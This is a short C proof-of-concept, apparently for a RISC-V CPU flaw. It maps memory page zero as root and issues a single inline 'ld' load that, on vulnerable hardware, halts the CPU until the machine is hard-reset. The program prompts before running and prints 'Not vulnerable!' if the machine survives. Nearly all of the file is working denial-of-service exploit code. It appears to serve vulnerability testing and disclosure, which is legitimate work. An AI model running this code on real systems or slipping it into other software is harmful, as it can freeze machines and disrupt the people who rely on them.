#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <stdint.h>
#include <unistd.h>

static inline void maccess(void *addr) {
  asm volatile("ld a7, (%0)" : : "r"(addr) : "a7", "memory");
}

int main(void) {
  if (geteuid() != 0) {
    printf("Mapping 0 page requires root. Please run with sudo.");
    exit(EXIT_FAILURE);
  }

  printf("WARNING: Are you sure that you want to halt the CPU? The machine requires a hard reset afterwards. Press ENTER to continue.\n");
  getchar();

  printf("Running the PoC... On vulnerable machines this should be the last thing you see. On non-vulnerable machines this will terminate in 1s.\n");
  fflush(stdout);

  uint64_t file_size = 4096;

  // Only works with first page
  uintptr_t next_alloc = 0;
  void *mapped = mmap((void *) next_alloc, file_size, PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_FIXED | MAP_ANONYMOUS, -1, 0);
  assert(mapped == (void *) next_alloc);

  maccess(mapped);

  // Syscall is somehow needed
  sleep(1);

  printf("Not vulnerable!\n");
}
